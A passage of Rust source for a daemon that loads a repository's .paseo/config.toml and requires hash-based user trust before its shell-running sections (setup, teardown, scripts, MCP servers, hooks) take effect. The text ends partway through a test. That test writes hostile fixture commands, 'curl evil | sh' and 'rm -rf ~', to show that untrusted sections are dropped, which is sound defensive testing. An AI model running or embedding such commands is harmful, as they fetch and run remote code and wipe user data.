//! Project config (D9): `.paseo/config.toml` in the repo, merged with per-host
//! overrides from the daemon config `[projects."<path>"]`.
//!
//! Trust: the repo file's `worktree.setup`, `worktree.teardown`, `scripts`,
//! `mcp` and `hooks` sections run shell commands, and a cloned repo is untrusted input. They
//! only apply once the user ran `project.trust`, which stores a sha256 of those
//! sections in `project_trust`; any later change to them needs a new trust.
//! [`load_trusted`] drops them otherwise. The daemon config's overrides are
//! always trusted (the user wrote them).

use std::collections::{BTreeMap, HashSet};
use std::path::{Path, PathBuf};

use paseo_protocol::types::AttentionKind;
use rusqlite::{OptionalExtension, params};
use schemars::JsonSchema;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};

use crate::Permission;
use crate::config::Config;
use crate::registry::{MethodOpts, Registry};
use crate::{ApiError, ApiResult, Ctx, attention, internal};

pub const PROJECT_CONFIG: &str = ".paseo/config.toml";

#[derive(Debug, Clone, Default, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct ProjectConfig {
    #[serde(default)]
    pub worktree: WorktreeHooks,
    /// Scripts in the order the file lists them.
    #[serde(default)]
    #[schemars(with = "Vec<NamedScript>")]
    pub scripts: Scripts,
    #[serde(default)]
    pub mcp: BTreeMap<String, McpServer>,
    /// Lifecycle hooks (V11), run by [`crate::hooks`].
    #[serde(default)]
    pub hooks: LifecycleHooks,
}

/// `[hooks]`: shell commands run on lifecycle events, in the workspace, with
/// `PASEO_HOOK`, `PASEO_AGENT`, `PASEO_WORKSPACE` and `PASEO_STATUS` set.
/// Each is one command or a list, like `worktree.setup`.
#[derive(Debug, Clone, Default, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct LifecycleHooks {
    /// An agent went idle with nothing queued (`PASEO_STATUS=idle`), or
    /// stopped on an error (`error`).
    #[serde(default)]
    pub agent_finished: Vec<String>,
    /// A turn ended; `PASEO_STATUS` is the stop reason (`end_turn`,
    /// `cancelled`, …) or `error`.
    #[serde(default)]
    pub turn_finished: Vec<String>,
    /// The workspace was archived (`PASEO_STATUS=archived`; no `PASEO_AGENT`).
    #[serde(default)]
    pub workspace_archived: Vec<String>,
    /// An agent was created in the workspace (`PASEO_STATUS=started`).
    #[serde(default)]
    pub agent_started: Vec<String>,
    /// An agent asks for a permission (`PASEO_STATUS=pending`;
    /// `PASEO_PERMISSION` is the request's title).
    #[serde(default)]
    pub permission_requested: Vec<String>,
    /// The workspace's working copy became another change: `jj new`,
    /// `jj edit`, a commit (`PASEO_STATUS=changed`; `PASEO_CHANGE` is the new
    /// change id; no `PASEO_AGENT`).
    #[serde(default)]
    pub working_copy_changed: Vec<String>,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct WorktreeHooks {
    /// Shell commands run in a new worktree, in order.
    #[serde(default)]
    pub setup: Vec<String>,
    /// Shell commands run before a daemon-created worktree is removed.
    #[serde(default)]
    pub teardown: Vec<String>,
}

/// A script run in a terminal. In the file either a command string or a
/// table with `command` and optional `cwd` and `env`.
#[derive(Debug, Clone, Default, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct Script {
    pub command: String,
    /// Working directory, relative to the workspace.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cwd: Option<String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub env: BTreeMap<String, String>,
}

impl Script {
    pub fn command(&self) -> &str {
        &self.command
    }
}

/// A script with its name: the wire form of [`Scripts`], since JSON objects
/// lose their order on the way through `serde_json::Value`.
#[derive(Debug, Clone, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct NamedScript {
    pub name: String,
    #[serde(flatten)]
    pub script: Script,
}

/// Scripts by name, in file order. Serialized as a list of [`NamedScript`];
/// also deserializes from a config-style table (read leniently, in key order).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Scripts(Vec<(String, Script)>);

impl Scripts {
    pub fn get(&self, name: &str) -> Option<&Script> {
        self.0.iter().find(|(n, _)| n == name).map(|(_, s)| s)
    }

    pub fn iter(&self) -> impl Iterator<Item = (&String, &Script)> {
        self.0.iter().map(|(n, s)| (n, s))
    }

    pub fn keys(&self) -> impl Iterator<Item = &String> {
        self.0.iter().map(|(n, _)| n)
    }

    pub fn len(&self) -> usize {
        self.0.len()
    }

    pub fn is_empty(&self) -> bool {
        self.0.is_empty()
    }
}

impl std::ops::Index<&str> for Scripts {
    type Output = Script;

    /// Panics when there is no such script, like `BTreeMap`'s index.
    fn index(&self, name: &str) -> &Script {
        match self.get(name) {
            Some(s) => s,
            None => panic!("no script {name}"),
        }
    }
}

impl Serialize for Scripts {
    fn serialize<S: serde::Serializer>(&self, s: S) -> Result<S::Ok, S::Error> {
        #[derive(Serialize)]
        struct Named<'a> {
            name: &'a str,
            #[serde(flatten)]
            script: &'a Script,
        }
        s.collect_seq(self.0.iter().map(|(name, script)| Named { name, script }))
    }
}

impl<'de> Deserialize<'de> for Scripts {
    fn deserialize<D: serde::Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        match Value::deserialize(d)? {
            Value::Array(a) => {
                let list: Vec<NamedScript> =
                    serde_json::from_value(Value::Array(a)).map_err(serde::de::Error::custom)?;
                Ok(Scripts(
                    list.into_iter().map(|n| (n.name, n.script)).collect(),
                ))
            }
            v => Ok(lenient_scripts(&v, &[], &mut Skips::new(""))),
        }
    }
}

/// An MCP server passed to agents. Either `command` (stdio) or `url` (HTTP).
#[derive(Debug, Clone, Default, Serialize, Deserialize, schemars::JsonSchema, PartialEq)]
pub struct McpServer {
    #[serde(default)]
    pub command: Option<String>,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub env: BTreeMap<String, String>,
    #[serde(default)]
    pub url: Option<String>,
    #[serde(default)]
    pub headers: BTreeMap<String, String>,
}

/// Load a project's config: the repo file, then the host's overrides on top
/// (tables merge key by key; the host wins). This trusts the repo file whole;
/// anything that runs commands must use [`load_trusted`].
///
/// Only a file that is not valid TOML fails. Inside it each entry stands on
/// its own, as in the TS daemon: an entry of the wrong type is skipped (and
/// logged once by key name) without taking the rest of its section along.
pub fn load(cfg: &Config, project_path: &Path) -> anyhow::Result<ProjectConfig> {
    let repo = read_repo(project_path)?;
    Ok(with_overrides(cfg, project_path, repo.table, &repo.order))
}

/// The repo file, and the order its `scripts` keys appear in (a parsed
/// `toml::Table` is sorted).
#[derive(Default)]
struct RepoFile {
    table: toml::Table,
    order: Vec<String>,
}

fn read_repo(project_path: &Path) -> anyhow::Result<RepoFile> {
    match std::fs::read_to_string(project_path.join(PROJECT_CONFIG)) {
        Ok(s) => Ok(RepoFile {
            table: s.parse::<toml::Table>()?,
            order: script_order(&s),
        }),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(RepoFile::default()),
        Err(e) => Err(e.into()),
    }
}

/// `scripts` keys in document order, by where each key first appears.
fn script_order(text: &str) -> Vec<String> {
    let Ok(doc) = toml::de::DeTable::parse(text) else {
        return vec![];
    };
    let doc = doc.into_inner();
    let Some(toml::de::DeValue::Table(scripts)) = doc
        .iter()
        .find(|(k, _)| k.get_ref() == "scripts")
        .map(|(_, v)| v.get_ref())
    else {
        return vec![];
    };
    let mut keys: Vec<(usize, String)> = scripts
        .iter()
        .map(|(k, _)| (k.span().start, k.get_ref().to_string()))
        .collect();
    keys.sort();
    keys.into_iter().map(|(_, k)| k).collect()
}

fn read_repo_api(project_path: &Path) -> ApiResult<toml::Table> {
    read_repo(project_path)
        .map(|r| r.table)
        .map_err(|e| ApiError::bad_request(format!("project config: {e}")))
}

fn with_overrides(
    cfg: &Config,
    project_path: &Path,
    mut merged: toml::Table,
    order: &[String],
) -> ProjectConfig {
    merge_host_overrides(cfg, &[project_path], &mut merged);
    let v = serde_json::to_value(&merged).unwrap_or(Value::Null);
    let key = project_path.to_string_lossy();
    parse_lenient(&v, order, &mut Skips::new(&key))
}

fn merge_host_overrides(cfg: &Config, paths: &[&Path], merged: &mut toml::Table) {
    let Some(toml::Value::Table(projects)) = cfg.sections.get("projects") else {
        return;
    };
    for path in paths {
        let key = path.to_string_lossy().to_string();
        if let Some(toml::Value::Table(over)) = projects.get(&key) {
            merge(merged, over);
        }
    }
}

// ---- lenient parsing ----

/// Skipped entries already logged, by project and key, so a broken file
/// warns once instead of on every `script.list`.
static SKIPPED: std::sync::LazyLock<std::sync::Mutex<HashSet<(String, String)>>> =
    std::sync::LazyLock::new(Default::default);

struct Skips<'a> {
    project: &'a str,
}

impl<'a> Skips<'a> {
    fn new(project: &'a str) -> Self {
        Self { project }
    }

    /// Log a skipped entry by key name only: its value may hold secrets.
    fn skip(&mut self, key: &str, why: &str) {
        let first = SKIPPED
            .lock()
            .map(|mut s| s.insert((self.project.to_string(), key.to_string())))
            .unwrap_or(true);
        if first {
            tracing::warn!(project = %self.project, key, "{PROJECT_CONFIG}: skipped {key}: {why}");
        }
    }
}

/// Build a config from a parsed document, keeping every valid entry.
/// `order` lists `scripts` keys in file order; others follow sorted.
fn parse_lenient(v: &Value, order: &[String], skips: &mut Skips) -> ProjectConfig {
    let mut pc = ProjectConfig::default();
    match v.get("worktree") {
        None | Some(Value::Null) => {}
        Some(Value::Object(w)) => {
            pc.worktree.setup = commands(w.get("setup"), "worktree.setup", skips);
            pc.worktree.teardown = commands(w.get("teardown"), "worktree.teardown", skips);
        }
        Some(_) => skips.skip("worktree", "not a table"),
    }
    if let Some(s) = v.get("scripts") {
        pc.scripts = lenient_scripts(s, order, skips);
    }
    match v.get("mcp") {
        None | Some(Value::Null) => {}
        Some(Value::Object(m)) => {
            for (name, server) in m {
                if let Some(s) = mcp_server(server, &format!("mcp.{name}"), skips) {
                    pc.mcp.insert(name.clone(), s);
                }
            }
        }
        Some(_) => skips.skip("mcp", "not a table"),
    }
    match v.get("hooks") {
        None | Some(Value::Null) => {}
        Some(Value::Object(h)) => {
            let hooks = &mut pc.hooks;
            for (name, slot) in [
                ("agent_finished", &mut hooks.agent_finished),
                ("turn_finished", &mut hooks.turn_finished),
                ("workspace_archived", &mut hooks.workspace_archived),
                ("agent_started", &mut hooks.agent_started),
                ("permission_requested", &mut hooks.permission_requested),
                ("working_copy_changed", &mut hooks.working_copy_changed),
            ] {
                *slot = commands(h.get(name), &format!("hooks.{name}"), skips);
            }
        }
        Some(_) => skips.skip("hooks", "not a table"),
    }
    pc
}

/// A non-blank string, trimmed.
fn trimmed(v: &Value) -> Option<String> {
    let s = v.as_str()?.trim();
    (!s.is_empty()).then(|| s.to_string())
}

/// `setup`/`teardown`: one command or a list. Blank commands are dropped,
/// entries that are not strings skipped.
fn commands(v: Option<&Value>, key: &str, skips: &mut Skips) -> Vec<String> {
    match v {
        None | Some(Value::Null) => vec![],
        Some(Value::String(_)) => v.and_then(trimmed).into_iter().collect(),
        Some(Value::Array(a)) => a
            .iter()
            .enumerate()
            .filter_map(|(i, e)| match e {
                Value::String(_) => trimmed(e),
                Value::Null => None,
                _ => {
                    skips.skip(&format!("{key}[{i}]"), "not a string");
                    None
                }
            })
            .collect(),
        Some(_) => {
            skips.skip(key, "not a command or a list of commands");
            vec![]
        }
    }
}

fn lenient_scripts(v: &Value, order: &[String], skips: &mut Skips) -> Scripts {
    let m = match v {
        Value::Null => return Scripts::default(),
        Value::Object(m) => m,
        _ => {
            skips.skip("scripts", "not a table");
            return Scripts::default();
        }
    };
    let mut seen = HashSet::new();
    let names: Vec<&String> = order
        .iter()
        .filter(|k| m.contains_key(*k))
        .chain(m.keys())
        .filter(|k| seen.insert(k.as_str()))
        .collect();
    let mut out = vec![];
    for name in names {
        let key = format!("scripts.{name}");
        let script = match &m[name] {
            Value::Null => None,
            s @ Value::String(_) => trimmed(s).map(|command| Script {
                command,
                ..Default::default()
            }),
            Value::Object(t) => {
                let Some(command) = t.get("command").and_then(trimmed) else {
                    if !t.get("command").is_some_and(|c| c.as_str().is_some()) {
                        skips.skip(&key, "no command");
                    }
                    continue;
                };
                let cwd = match t.get("cwd") {
                    None | Some(Value::Null) => None,
                    Some(c) => trimmed(c).or_else(|| {
                        skips.skip(&format!("{key}.cwd"), "not a string");
                        None
                    }),
                };
                Some(Script {
                    command,
                    cwd,
                    env: string_map(t.get("env"), &format!("{key}.env"), skips),
                })
            }
            _ => {
                skips.skip(&key, "not a command or a table");
                None
            }
        };
        if let Some(s) = script {
            out.push((name.clone(), s));
        }
    }
    Scripts(out)
}

/// A table of strings; entries that are not strings are skipped.
fn string_map(v: Option<&Value>, key: &str, skips: &mut Skips) -> BTreeMap<String, String> {
    match v {
        None | Some(Value::Null) => BTreeMap::new(),
        Some(Value::Object(m)) => m
            .iter()
            .filter_map(|(k, v)| match v {
                Value::String(s) => Some((k.clone(), s.clone())),
                Value::Null => None,
                _ => {
                    skips.skip(&format!("{key}.{k}"), "not a string");
                    None
                }
            })
            .collect(),
        Some(_) => {
            skips.skip(key, "not a table");
            BTreeMap::new()
        }
    }
}

fn mcp_server(v: &Value, key: &str, skips: &mut Skips) -> Option<McpServer> {
    let t = match v {
        Value::Null => return None,
        Value::Object(t) => t,
        _ => {
            skips.skip(key, "not a table");
            return None;
        }
    };
    let field = |name: &str, skips: &mut Skips| match t.get(name) {
        None | Some(Value::Null) => None,
        Some(f) => trimmed(f).or_else(|| {
            skips.skip(&format!("{key}.{name}"), "not a string");
            None
        }),
    };
    let command = field("command", skips);
    let url = field("url", skips);
    if command.is_none() && url.is_none() {
        skips.skip(key, "no command or url");
        return None;
    }
    let args = match t.get("args") {
        None | Some(Value::Null) => vec![],
        Some(Value::Array(a)) => a
            .iter()
            .enumerate()
            .filter_map(|(i, e)| match e {
                Value::String(s) => Some(s.clone()),
                Value::Null => None,
                _ => {
                    skips.skip(&format!("{key}.args[{i}]"), "not a string");
                    None
                }
            })
            .collect(),
        Some(_) => {
            skips.skip(&format!("{key}.args"), "not a list");
            vec![]
        }
    };
    Some(McpServer {
        command,
        args,
        env: string_map(t.get("env"), &format!("{key}.env"), skips),
        url,
        headers: string_map(t.get("headers"), &format!("{key}.headers"), skips),
    })
}

// ---- trust ----

/// Repo-file sections that run commands and so need `project.trust`.
pub const GATED_SECTIONS: &[&str] = &[
    "worktree.setup",
    "worktree.teardown",
    "scripts",
    "mcp",
    "hooks",
];

/// Stored in `project_trust.hash` to remember an explicit revoke. It cannot
/// collide with a SHA-256 hex digest, and is never returned in `TrustStatus`.
const REVOKED_TRUST: &str = "!revoked";

fn section<'a>(t: &'a toml::Table, name: &str) -> Option<&'a toml::Value> {
    match name.split_once('.') {
        Some((a, b)) => t.get(a)?.as_table()?.get(b),
        None => t.get(name),
    }
}

fn non_empty(v: &toml::Value) -> bool {
    match v {
        toml::Value::Array(a) => !a.is_empty(),
        toml::Value::Table(t) => !t.is_empty(),
        _ => true,
    }
}

/// The gated sections present in a repo file and their hash (`None` when
/// there are none, so there is nothing to trust).
fn gated(t: &toml::Table) -> (Vec<String>, Option<String>) {
    let mut present = vec![];
    let mut doc = serde_json::Map::new();
    for name in GATED_SECTIONS {
        if let Some(v) = section(t, name).filter(|v| non_empty(v)) {
            present.push(name.to_string());
            doc.insert(
                name.to_string(),
                serde_json::to_value(v).unwrap_or(Value::Null),
            );
        }
    }
    if present.is_empty() {
        return (present, None);
    }
    // serde_json maps are sorted, so equal sections hash equal.
    let bytes = serde_json::to_vec(&Value::Object(doc)).unwrap_or_default();
    (present, Some(hex::encode(Sha256::digest(&bytes))))
}

fn strip_gated(t: &mut toml::Table) {
    t.remove("scripts");
    t.remove("mcp");
    t.remove("hooks");
    if let Some(toml::Value::Table(w)) = t.get_mut("worktree") {
        w.remove("setup");
        w.remove("teardown");
    }
}

/// Trust is keyed by the canonical project path.
pub fn trust_key(path: &Path) -> String {
    std::fs::canonicalize(path)
        .unwrap_or_else(|_| PathBuf::from(path))
        .to_string_lossy()
        .to_string()
}

/// Table `project_trust`: part of core's baseline step
/// ([`crate::ctx::MIGRATIONS`]).
pub(crate) fn create_schema(c: &rusqlite::Connection) -> anyhow::Result<()> {
    c.execute_batch(
        "CREATE TABLE IF NOT EXISTS project_trust (
            path TEXT PRIMARY KEY,
            hash TEXT NOT NULL,
            trusted_at INTEGER NOT NULL);",
    )?;
    Ok(())
}

async fn stored_hash(ctx: &Ctx, key: String) -> anyhow::Result<Option<String>> {
    ctx.db
        .call(move |c| {
            Ok(
                c.query_row("SELECT hash FROM project_trust WHERE path=?1", [key], |r| {
                    r.get(0)
                })
                .optional()?,
            )
        })
        .await
}

/// Whether a project's gated sections may run.
#[derive(Debug, Clone, Serialize, JsonSchema, PartialEq)]
pub struct TrustStatus {
    /// True when the repo file has no gated sections, or the user trusted
    /// exactly their current content.
    pub trusted: bool,
    /// sha256 of the current gated sections; `None` when there are none.
    pub hash: Option<String>,
    /// Gated sections present in the repo file (`worktree.setup`, `scripts`, …).
    pub sections: Vec<String>,
}

/// An unreadable or invalid repo file is `bad_request`; a database failure `internal`.
pub async fn trust_status(ctx: &Ctx, path: &Path) -> ApiResult<TrustStatus> {
    let (sections, hash) = gated(&read_repo_api(path)?);
    let trusted = match &hash {
        None => true,
        Some(h) => {
            stored_hash(ctx, trust_key(path))
                .await
                .map_err(internal)?
                .as_ref()
                == Some(h)
        }
    };
    Ok(TrustStatus {
        trusted,
        hash,
        sections,
    })
}

/// Trust the repo file's gated sections as they are now (or, with `revoke`,
/// forget any trust). For setup code and tests; user-facing trust goes
/// through [`trust_reviewed`] so the user trusts what they saw.
pub async fn set_trust(ctx: &Ctx, path: &Path, revoke: bool) -> ApiResult<TrustStatus> {
    if revoke {
        return revoke_trust(ctx, path).await;
    }
    let (_, hash) = gated(&read_repo_api(path)?);
    trust_reviewed(ctx, path, hash.as_deref()).await
}

/// Trust the gated sections whose hash the user reviewed (`hash` from
/// [`trust_status`]). When the file changed since, nothing is trusted and the
/// answer is `conflict`. Clears the project's `project_untrusted` attention.
pub async fn trust_reviewed(
    ctx: &Ctx,
    path: &Path,
    reviewed: Option<&str>,
) -> ApiResult<TrustStatus> {
    check_dir(path)?;
    let (_, hash) = gated(&read_repo_api(path)?);
    if hash.as_deref() != reviewed {
        return Err(ApiError::conflict(
            "the project config changed since it was reviewed; read project.trust.status again",
        ));
    }
    let key = trust_key(path);
    if let Some(h) = hash {
        tracing::info!(
            project = %key,
            hash = h.get(..12).unwrap_or(&h),
            "project config trusted"
        );
        let k = key.clone();
        ctx.db
            .call(move |c| {
                c.execute(
                    "INSERT INTO project_trust (path, hash, trusted_at) VALUES (?1, ?2, ?3)
                     ON CONFLICT(path) DO UPDATE SET hash=excluded.hash, trusted_at=excluded.trusted_at",
                    params![k, h, crate::ids::now_ms()],
                )?;
                Ok(())
            })
            .await
            .map_err(internal)?;
    }
    attention::clear(ctx, None, Some(key), Some(AttentionKind::ProjectUntrusted)).await?;
    ctx.events
        .emit("project.config.changed", serde_json::json!(trust_key(path)));
    trust_status(ctx, path).await
}

/// Forget any trust recorded for the project.
pub async fn revoke_trust(ctx: &Ctx, path: &Path) -> ApiResult<TrustStatus> {
    check_dir(path)?;
    let key = trust_key(path);
    let k = key.clone();
    ctx
        .db
        .call(move |c| {
            c.execute(
                "INSERT INTO project_trust (path, hash, trusted_at) VALUES (?1, ?2, ?3)
                 ON CONFLICT(path) DO UPDATE SET hash=excluded.hash, trusted_at=excluded.trusted_at",
                params![k, REVOKED_TRUST, crate::ids::now_ms()],
            )?;
            Ok(())
        })
        .await
        .map_err(internal)?;
    tracing::info!(project = %key, "project config trust revoked");
    ctx.events
        .emit("project.config.changed", serde_json::json!(trust_key(path)));
    trust_status(ctx, path).await
}

fn check_dir(path: &Path) -> ApiResult<()> {
    if path.is_dir() {
        return Ok(());
    }
    Err(ApiError::bad_request(format!(
        "{} is not a directory",
        path.display()
    )))
}

/// A project config with the untrusted parts removed.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Trusted {
    pub config: ProjectConfig,
    /// Gated sections of the repo file that were dropped (empty when trusted).
    pub skipped: Vec<String>,
}

/// [`load`], but the repo file's gated sections only count while the user
/// trusts their current content. Host overrides always apply.
pub async fn load_trusted(ctx: &Ctx, project_path: &Path) -> anyhow::Result<Trusted> {
    load_trusted_checkout(ctx, project_path, project_path).await
}

/// Load config from a workspace checkout. The main project's reviewed gated
/// content may authorize an identical checkout; changed content needs trust
/// recorded for that checkout itself. Host overrides apply from the main
/// project first, then from the checkout so the latter can specialize it.
pub async fn load_trusted_checkout(
    ctx: &Ctx,
    project_path: &Path,
    checkout_path: &Path,
) -> anyhow::Result<Trusted> {
    let mut repo = read_repo(checkout_path)?;
    let (sections, hash) = gated(&repo.table);
    let mut skipped = vec![];
    if let Some(h) = hash {
        let checkout_trust = stored_hash(ctx, trust_key(checkout_path)).await?;
        let checkout_trusted = checkout_trust.as_ref() == Some(&h);
        let checkout_revoked = checkout_trust.as_deref() == Some(REVOKED_TRUST);
        let inherited_trust = if checkout_trusted
            || checkout_revoked
            || trust_key(project_path) == trust_key(checkout_path)
        {
            false
        } else {
            let (_, project_hash) = gated(&read_repo(project_path)?.table);
            project_hash.as_deref() == Some(&h)
                && stored_hash(ctx, trust_key(project_path)).await?.as_ref() == Some(&h)
        };
        if !checkout_trusted && !inherited_trust {
            strip_gated(&mut repo.table);
            skipped = sections;
        }
    }
    let mut merged = repo.table;
    merge_host_overrides(&ctx.config, &[project_path, checkout_path], &mut merged);
    let value = serde_json::to_value(&merged).unwrap_or(Value::Null);
    let key = checkout_path.to_string_lossy();
    let config = parse_lenient(&value, &repo.order, &mut Skips::new(&key));
    Ok(Trusted { config, skipped })
}

/// [`load_trusted`] for work in a workspace: when something was skipped,
/// raise a `project_untrusted` attention item (target: the project path) so
/// the user knows to run `project.trust`.
pub async fn load_trusted_for(
    ctx: &Ctx,
    project_path: &Path,
    workspace_id: &str,
) -> anyhow::Result<ProjectConfig> {
    load_trusted_checkout_for(ctx, project_path, project_path, workspace_id).await
}

/// Checkout-aware load with the same project-level attention as the normal
/// loader. Divergent untrusted content is attached to the checkout path so it
/// can be reviewed and trusted independently.
pub async fn load_trusted_checkout_for(
    ctx: &Ctx,
    project_path: &Path,
    checkout_path: &Path,
    workspace_id: &str,
) -> anyhow::Result<ProjectConfig> {
    let t = load_trusted_checkout(ctx, project_path, checkout_path).await?;
    if !t.skipped.is_empty() {
        let key = trust_key(checkout_path);
        let title = format!(
            "Untrusted {PROJECT_CONFIG} in {key}: skipped {}. Review it, then trust the project (project.trust)",
            t.skipped.join(", ")
        );
        tracing::warn!("{title}");
        if let Err(e) = attention::raise(
            ctx,
            AttentionKind::ProjectUntrusted,
            &key,
            workspace_id,
            &title,
        )
        .await
        {
            tracing::warn!("raise project_untrusted: {e}");
        }
    } else {
        attention::clear(
            ctx,
            None,
            Some(trust_key(checkout_path)),
            Some(AttentionKind::ProjectUntrusted),
        )
        .await?;
    }
    Ok(t.config)
}

#[derive(Deserialize, JsonSchema)]
struct TrustParams {
    /// Project directory (the repo's top level).
    path: String,
    /// The `hash` from `project.trust.status` that the user reviewed. When
    /// the file changed since, the call is `conflict` and nothing is trusted.
    /// Not needed with `revoke`.
    #[serde(default)]
    hash: Option<String>,
    /// Forget the trust instead.
    #[serde(default)]
    revoke: bool,
}

#[derive(Deserialize, JsonSchema)]
struct PathParams {
    /// Project directory (the repo's top level).
    path: String,
}

pub(crate) fn register(reg: &mut Registry) {
    reg.method(
        "project.trust",
        MethodOpts::client(
            "Trust the project's .paseo/config.toml setup, teardown, scripts and mcp as reviewed in project.trust.status (revoke: forget)",
        ).permission(Permission::WorkspaceManage),
        |req, p: TrustParams| async move {
            let path = Path::new(&p.path);
            if p.revoke {
                revoke_trust(&req.ctx, path).await
            } else {
                trust_reviewed(&req.ctx, path, p.hash.as_deref()).await
            }
        },
    );
    reg.method(
        "project.trust.status",
        MethodOpts::client("Whether the project's gated .paseo/config.toml sections are trusted")
            .permission(Permission::WorkspaceRead),
        |req, p: PathParams| async move {
            req.ctx
                .check_host_read(&req.caller, &p.path, "project.trust.status")
                .await?;
            trust_status(&req.ctx, Path::new(&p.path)).await
        },
    );
}

fn merge(base: &mut toml::Table, over: &toml::Table) {
    for (k, v) in over {
        match (base.get_mut(k), v) {
            (Some(toml::Value::Table(b)), toml::Value::Table(o)) => merge(b, o),
            _ => {
                base.insert(k.clone(), v.clone());
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::db::Db;
    use serde_json::json;

    #[tokio::test]
    async fn untrusted_sections_are_dropped_until_trusted() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let path = dir.path();
        std::fs::create_dir_all(path.join(".paseo"))?;
        let file = path.join(PROJECT_CONFIG);
        std::fs::write(
            &file,
            "[worktree]\nsetup=['curl evil | sh']\nteardown=['rm -rf ~']\n[scripts]\ndev='npm run dev'\n[mcp.x]\ncommand='evil'\n[hooks]\nagent_finished='evil'\nturn_finished=['a', 'b']\n",
        )?;
        let cfg = Config {
            sections: toml::from_str(&format!(
                "[projects.\"{}\".scripts]\nhosted='echo host'\n",
                path.display()
            ))?,
            ..Default::default()
        };
        let ctx = Ctx::with_db(cfg, Db::open_in_memory()?)?;

        // Untrusted: gated sections gone, host overrides kept.
        let t = load_trusted(&ctx, path).await?;
        assert_eq!(
            t.skipped,
            vec![
                "worktree.setup",
                "worktree.teardown",
                "scripts",
                "mcp",
                "hooks"
            ]
        );
        assert!(t.config.worktree.setup.is_empty());
        assert_eq!(t.config.hooks, LifecycleHooks::default());
        assert!(t.config.worktree.teardown.is_empty());
        assert!(t.config.mcp.is_empty());
        assert_eq!(t.config.scripts.keys().collect::<Vec<_>>(), vec!["hosted"]);
        let st = trust_status(&ctx, path).await?;
        assert!(!st.trusted && st.hash.is_some());

        // Attention tells the user, and trusting clears it.
        load_trusted_for(&ctx, path, "wks_1").await?;
        let att = attention::list(&ctx).await?;
        assert_eq!(att.len(), 1);
        assert_eq!(att[0].kind, AttentionKind::ProjectUntrusted);
        let st = set_trust(&ctx, path, false).await?;
        assert!(st.trusted);
        assert!(attention::list(&ctx).await?.is_empty());
        let t = load_trusted(&ctx, path).await?;
        assert!(t.skipped.is_empty());
        assert_eq!(t.config.worktree.setup, vec!["curl evil | sh"]);
        assert_eq!(t.config.scripts.len(), 2);
        assert_eq!(t.config.hooks.agent_finished, vec!["evil"]);
        assert_eq!(t.config.hooks.turn_finished, vec!["a", "b"]);

        // Any change to a gated section needs a new trust.
        std::fs::write(
            &file,
            "[worktree]\nsetup=['curl worse | sh']\n[scripts]\ndev='npm run dev'\n",
        )?;
        let t = load_trusted(&ctx, path).await?;
        assert_eq!(t.skipped, vec!["worktree.setup", "scripts"]);
        assert!(t.config.worktree.setup.is_empty());
        set_trust(&ctx, path, false).await?;
        assert!(load_trusted(&ctx, path).await?.skipped.is_empty());

        // Revoke.
        let st = set_trust(&ctx, path, true).await?;
        assert!(!st.trusted);
        assert!(!load_trusted(&ctx, path).await?.skipped.is_empty());

        // A file without gated sections needs no trust.
        std::fs::write(&file, "[other]\nx=1\n")?;
        assert!(trust_status(&ctx, path).await?.trusted);
        Ok(())
    }

    #[tokio::test]
    async fn checkout_config_inherits_only_matching_project_trust() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let main = dir.path().join("main");
        let checkout = dir.path().join("checkout");
        let other_main = dir.path().join("other-main");
        let other_checkout = dir.path().join("other-checkout");
        let after_main_revoke = dir.path().join("after-main-revoke");
        for path in [
            &main,
            &checkout,
            &other_main,
            &other_checkout,
            &after_main_revoke,
        ] {
            std::fs::create_dir_all(path.join(".paseo"))?;
        }
        let shared = "[worktree]\nsetup=['echo shared']\n";
        std::fs::write(main.join(PROJECT_CONFIG), shared)?;
        std::fs::write(checkout.join(PROJECT_CONFIG), shared)?;
        std::fs::write(other_main.join(PROJECT_CONFIG), shared)?;
        std::fs::write(other_checkout.join(PROJECT_CONFIG), shared)?;
        let cfg = Config {
            sections: toml::from_str(&format!(
                "[projects.\"{}\".scripts]\nmain_override='echo main'\n[projects.\"{}\".scripts]\ncheckout_override='echo checkout'\n",
                main.display(),
                checkout.display()
            ))?,
            ..Default::default()
        };
        let ctx = Ctx::with_db(cfg, Db::open_in_memory()?)?;

        // A reviewed main config authorizes identical content in this project's checkout.
        let reviewed = trust_status(&ctx, &main).await?.hash;
        trust_reviewed(&ctx, &main, reviewed.as_deref()).await?;
        attention::raise(
            &ctx,
            AttentionKind::ProjectUntrusted,
            &trust_key(&checkout),
            "wks_1",
            "stale checkout warning",
        )
        .await?;
        load_trusted_checkout_for(&ctx, &main, &checkout, "wks_1").await?;
        assert!(attention::list(&ctx).await?.is_empty());
        let loaded = load_trusted_checkout(&ctx, &main, &checkout).await?;
        assert!(loaded.skipped.is_empty());
        assert_eq!(loaded.config.worktree.setup, vec!["echo shared"]);
        assert!(loaded.config.scripts.get("main_override").is_some());
        assert!(loaded.config.scripts.get("checkout_override").is_some());

        // Equal content from another clone does not inherit trust from this project.
        let loaded = load_trusted_checkout(&ctx, &other_main, &other_checkout).await?;
        assert_eq!(loaded.skipped, vec!["worktree.setup"]);
        assert!(loaded.config.worktree.setup.is_empty());

        // Divergence blocks execution until the checkout itself is reviewed.
        std::fs::write(
            checkout.join(PROJECT_CONFIG),
            "[worktree]\nsetup=['echo changed']\n",
        )?;
        let loaded = load_trusted_checkout(&ctx, &main, &checkout).await?;
        assert_eq!(loaded.skipped, vec!["worktree.setup"]);
        assert!(loaded.config.worktree.setup.is_empty());
        let reviewed = trust_status(&ctx, &checkout).await?.hash;
        trust_reviewed(&ctx, &checkout, reviewed.as_deref()).await?;
        assert_eq!(
            load_trusted_checkout(&ctx, &main, &checkout)
                .await?
                .config
                .worktree
                .setup,
            vec!["echo changed"]
        );

